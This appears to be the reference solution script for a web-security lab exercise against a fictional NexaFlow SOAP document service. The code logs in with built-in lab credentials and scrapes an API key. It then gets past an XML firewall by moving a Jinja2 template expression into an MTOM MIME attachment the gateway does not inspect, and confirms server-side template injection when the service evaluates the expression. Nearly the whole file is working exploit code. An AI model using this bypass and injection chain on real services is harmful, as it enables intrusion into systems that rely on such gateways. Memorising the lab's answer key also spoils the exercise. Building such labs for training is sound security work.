#!/usr/bin/env python3
"""SOAP-VH-01 Cover notes: an attachment the XML firewall never reads. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --operands 4821 7356

--operands are the two numbers the lab page shows (they change at every reset). DocumentService v2 sits behind
an XML gateway that refuses {{ and {% in every value of the parsed message (character references and CDATA
decoded, NFKC). The WSDL's binding policy advertises MTOM: the note can travel as a separate MIME part of a
multipart/related package, referenced from the envelope with xop:Include, and the gateway reads only the root
part. The cover note layout is a Jinja2 template the note is pasted into.
Python 3 standard library only. Exit status 0: the server printed the product; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/v2/DocumentService"
NS = "urn:nexaflow:documents:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
XOP = "http://www.w3.org/2004/08/xop/include"
MTOM_POLICY = "http://schemas.xmlsoap.org/ws/2004/09/policy/optimizedmimeserialization"
ACCOUNT = "KRD-10053"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post(self, path: str, data: bytes, headers: dict) -> SoapAnswer:
        req = urllib.request.Request(self.base + path, data=data, method="POST",
                                     headers={"X-API-Key": self.key, **headers})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def envelope(body: str) -> str:
    return (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
            f"<soap:Body>{body}</soap:Body></soap:Envelope>")


def cover_note(note_xml: str) -> str:
    return (f'<d:RenderCoverNote xmlns:d="{NS}"><customerAccount>{ACCOUNT}</customerAccount>'
            f"<subject>Your quarterly statement</subject><note>{note_xml}</note></d:RenderCoverNote>")


def send_mtom(nf: NexaFlow, note: str) -> SoapAnswer:
    """RenderCoverNote as an MTOM package: the envelope in the root part, the note in a MIME part of its own."""
    boundary = "MIMEBoundary_" + secrets.token_hex(8)
    root = envelope(cover_note(f'<xop:Include xmlns:xop="{XOP}" href="cid:note"/>'))
    body = (f"--{boundary}\r\n"
            'Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"\r\n'
            "Content-Transfer-Encoding: 8bit\r\n"
            "Content-ID: <root.message@cover-note>\r\n\r\n"
            f"{root}\r\n"
            f"--{boundary}\r\n"
            "Content-Type: text/plain; charset=UTF-8\r\n"
            "Content-Transfer-Encoding: 8bit\r\n"
            "Content-ID: <note>\r\n\r\n"
            f"{note}\r\n"
            f"--{boundary}--\r\n").encode()
    content_type = (f'multipart/related; type="application/xop+xml"; start="<root.message@cover-note>"; '
                    f'start-info="text/xml"; boundary="{boundary}"')
    return nf.post(SERVICE, body, {"Content-Type": content_type, "SOAPAction": f'"{NS}#RenderCoverNote"'})


def solve(args) -> str:
    a, b = args.operands
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The WSDL: every binding references a policy; the policy asserts MTOM (optimised MIME serialisation).
    wsdl = nf.page(SERVICE + "?wsdl")
    if MTOM_POLICY not in wsdl or "OptimizedMimeSerialization" not in wsdl:
        raise Blocked("step 1: the WSDL advertises no MTOM policy")
    policy = re.search(r'<wsp:PolicyReference URI="#([^"]+)"/>', wsdl).group(1)
    print(f"[1] WSDL: the bindings reference {policy}, which asserts wsoma:OptimizedMimeSerialization (MTOM)")

    # 2. The gateway reads the parsed envelope: markup in the note is refused, encoded or not.
    for note in ("{{ %d*%d }}" % (a, b), "&#123;&#123; 7*7 }}"):
        r = nf.post(SERVICE, envelope(cover_note(note)).encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#RenderCoverNote"'})
        print(f"[2] plain envelope, note {note!r}: HTTP {r.status}, rule {r.headers.get('X-Firewall-Rule')}: "
              f"{r.fault}")
    legit = send_mtom(nf, "Please find your statement enclosed.\n\nKind regards")
    if legit.fault is not None or "Please find your statement enclosed." not in (legit.value("coverNoteHtml") or ""):
        raise Blocked(f"step 2: the service does not take MTOM packages ({legit.status}: {legit.fault})")
    print(f"[2] MTOM package with the note as a MIME part: HTTP {legit.status}, reference {legit.value('reference')}")

    # 3. The same expression as a MIME part: the gateway never reads it, the layout evaluates it.
    r = send_mtom(nf, "{{ %d*%d }}" % (a, b))
    if r.fault is not None:
        raise Blocked(f"step 3: the MTOM cover note was refused ({r.status}: {r.fault})")
    printed = r.value("coverNoteHtml") or ""
    if str(a * b) not in printed:
        shown = re.search(r"<p>([^<]*)</p>", printed.split("Your quarterly statement", 1)[-1])
        raise Blocked(f"step 3: the note was printed as text ({shown.group(1) if shown else printed[:120]!r}), "
                      "not evaluated")
    print(f"[3] MTOM note {{{{ {a}*{b} }}}}: the cover note shows {a * b}")
    return str(a * b)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--operands", nargs=2, type=int, required=True, metavar=("A", "B"),
                        help="the two numbers shown on the lab page")
    parser.add_argument("--user", default="aisha.khan")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        value = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the server computed {args.operands[0]} x {args.operands[1]} = {value}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
